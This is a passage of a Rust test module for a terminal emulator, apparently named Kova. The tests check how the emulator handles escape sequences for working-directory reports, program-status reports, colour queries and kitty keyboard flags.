        if let (Some(&first), Some(&last)) = (nonblank.first(), nonblank.last()) {
            let mut i = first;
            while i <= last {
                if texts[i].is_empty() {
                    let start = i;
                    while i <= last && texts[i].is_empty() {
                        i += 1;
                    }
                    if i - start >= 3 {
                        println!("INTERIOR BLANK BAND: rows {}..{} ({} rows)", start, i - 1, i - start);
                    }
                } else {
                    i += 1;
                }
            }
        }
    }

    #[test]
    fn osc7_cwd_is_percent_decoded() {
        let term = drive(20, 5, &[b"\x1b]7;file://mac/Users/me/Library/Application%20Support/X\x07"]);
        assert_eq!(term.read().cwd.as_deref(), Some("/Users/me/Library/Application Support/X"));
        // UTF-8 escapes, and a plain path is left alone.
        let term = drive(20, 5, &[b"\x1b]7;file://mac/tmp/caf%C3%A9\x07"]);
        assert_eq!(term.read().cwd.as_deref(), Some("/tmp/caf\u{e9}"));
        let term = drive(20, 5, &[b"\x1b]7;file://mac/tmp/plain\x07"]);
        assert_eq!(term.read().cwd.as_deref(), Some("/tmp/plain"));
    }

    #[test]
    fn percent_decode_keeps_malformed_escapes() {
        assert_eq!(percent_decode("/a%2"), "/a%2");
        assert_eq!(percent_decode("/a%zz/b"), "/a%zz/b");
        assert_eq!(percent_decode("/100%25"), "/100%");
    }

    // --- OSC 7501 (Program Status Protocol) and the kitty flags reply ---

    /// Feed raw bytes and return what the terminal wrote back to the program.
    /// `name` makes the temp file unique: tests run in parallel.
    fn drive_capturing(name: &str, bytes: &[u8]) -> Vec<u8> {
        let term = Arc::new(RwLock::new(TerminalState::new(
            20, 5, 100, DEFAULT_FG, DEFAULT_BG,
        )));
        let path = std::env::temp_dir().join(format!("kova-reply-{}-{}.out", std::process::id(), name));
        let file = std::fs::OpenOptions::new()
            .create(true)
            .write(true)
            .truncate(true)
            .open(&path)
            .unwrap();
        let writer: Arc<OwnedFd> = Arc::new(file.into());
        let mut parser = vte::Parser::new();
        let mut handler = VteHandler::new(term, writer);
        parser.advance(&mut handler, bytes);
        handler.apply_ops();
        let out = std::fs::read(&path).unwrap();
        let _ = std::fs::remove_file(&path);
        out
    }

    #[test]
    fn osc7501_query_is_answered_with_the_states_we_accept() {
        let reply = drive_capturing("7501-query", b"\x1b]7501;?\x1b\\");
        assert_eq!(reply, program_status::QUERY_REPLY.to_vec());
    }

    /// A TUI (pi, and anything else that picks its own colours) asks OSC 11, OSC 10
    /// and one OSC 4 per palette slot before it draws. Each answer has to name the
    /// colour Kova actually uses, or the client falls back to a dull theme: pi then
    /// paints no panel background at all, which is what hid the user-message block.
    #[test]
    fn colour_queries_are_answered_with_the_colours_kova_draws() {
        let reply = drive_capturing("colour-query", b"\x1b]11;?\x07\x1b]10;?\x07\x1b]4;1;?\x07");
        let [fr, fg, fb] = DEFAULT_FG;
        let [br, bg, bb] = DEFAULT_BG;
        let [r, g, b] = AnsiColor::from_index(1).to_rgb();
        assert_eq!(
            String::from_utf8(reply).unwrap(),
            format!(
                "\x1b]11;rgb:{br:02x}{br:02x}/{bg:02x}{bg:02x}/{bb:02x}{bb:02x}\x1b\\\
                 \x1b]10;rgb:{fr:02x}{fr:02x}/{fg:02x}{fg:02x}/{fb:02x}{fb:02x}\x1b\\\
                 \x1b]4;1;rgb:{r:02x}{r:02x}/{g:02x}{g:02x}/{b:02x}{b:02x}\x1b\\"
            )
        );
    }

    /// Several pairs in one OSC 4, and a palette index above 15.
    #[test]
    fn one_osc4_carries_several_pairs() {
        let reply = drive_capturing("colour-query-pairs", b"\x1b]4;0;?;200;?\x07");
        let text = String::from_utf8(reply).unwrap();
        let [r0, g0, b0] = AnsiColor::from_256(0);
        let [r2, g2, b2] = AnsiColor::from_256(200);
        assert_eq!(
            text,
            format!(
                "\x1b]4;0;rgb:{r0:02x}{r0:02x}/{g0:02x}{g0:02x}/{b0:02x}{b0:02x}\x1b\\\
                 \x1b]4;200;rgb:{r2:02x}{r2:02x}/{g2:02x}{g2:02x}/{b2:02x}{b2:02x}\x1b\\"
            )
        );
    }

    /// Setting a colour is not implemented and must stay silent: answering a set
    /// request would inject bytes the client never asked for.
    #[test]
    fn colour_set_requests_are_not_answered() {
        let reply = drive_capturing(
            "colour-set",
            b"\x1b]11;rgb:0000/0000/0000\x07\x1b]4;1;rgb:ffff/0000/0000\x07\x1b]10;not-a-query\x07",
        );
        assert!(
            reply.is_empty(),
            "unexpected reply: {:?}",
            String::from_utf8_lossy(&reply)
        );
    }

    #[test]
    fn osc7501_report_lands_on_the_terminal_and_clear_removes_it() {
        // `state=working:app=pi:msg=dGVzdA==` ('test'), ST-terminated like Pi sends it.
        let term = drive(20, 5, &[b"\x1b]7501;state=working:app=pi:msg=dGVzdA==\x1b\\"]);
        {
            let t = term.read();
            let status = t.program_status.as_ref().expect("a record");
            assert_eq!(status.state, Some(program_status::ProgramState::Working));
            assert_eq!(status.app.as_deref(), Some("pi"));
            assert_eq!(status.msg.as_deref(), Some("test"));
        }
        feed(&term, b"\x1b]7501;state=clear\x07");
        assert_eq!(term.read().program_status, None, "clear removes the record");
    }

    #[test]
    fn prompt_marks_from_a_running_program_leave_its_working_record_alone() {
        // omp ends each repaint of its prompt with 133;B, C and D, mid-run: the
        // pane has to stay counted as busy through them.
        let term = drive(20, 5, &[b"\x1b]7501;state=working:app=omp\x1b\\"]);
        feed(&term, b"\x1b]133;A\x07\x1b]133;B\x07\x1b]133;C\x07\x1b]133;D;0\x07");
        let t = term.read();
        let status = t.program_status.as_ref().expect("the record survives");
        assert_eq!(status.state, Some(program_status::ProgramState::Working));
    }

    #[test]
    fn osc7501_garbage_leaves_the_previous_record_alone() {
        let term = drive(20, 5, &[b"\x1b]7501;state=blocked:kind=permission\x1b\\"]);
        assert!(term.read().program_status.is_some());
        // Unknown state, then a child record: both ignored whole.
        feed(&term, b"\x1b]7501;state=deploying\x07");
        feed(&term, b"\x1b]7501;state=idle:id=child\x07");
        let t = term.read();
        let status = t.program_status.as_ref().expect("the first record survives");
        assert_eq!(status.state, Some(program_status::ProgramState::Blocked));
        assert_eq!(status.kind, Some(program_status::BlockedKind::Permission));
    }

    #[test]
    fn osc7501_is_not_printed_to_the_grid() {
        let term = drive(20, 5, &[b"\x1b]7501;state=working\x07X"]);
        assert_eq!(term.read().visible_lines()[0][0].c, 'X');
    }

    #[test]
    fn kitty_flags_are_reported_without_the_bits_we_do_not_implement() {
        // Pi pushes 7 (disambiguate + event types + alternate keys) and asks
        // what came out: we only implement bit 1, and say so.
        let reply = drive_capturing("kitty-flags", b"\x1b[>7u\x1b[?u");
        assert_eq!(reply, b"\x1b[?1u".to_vec(), "got {:?}", String::from_utf8_lossy(&reply));
        // Popping the stack brings the reply back to the default: nothing on.
        let reply = drive_capturing("kitty-pop", b"\x1b[>7u\x1b[<u\x1b[?u");
        assert_eq!(reply, b"\x1b[?0u".to_vec());
    }
}
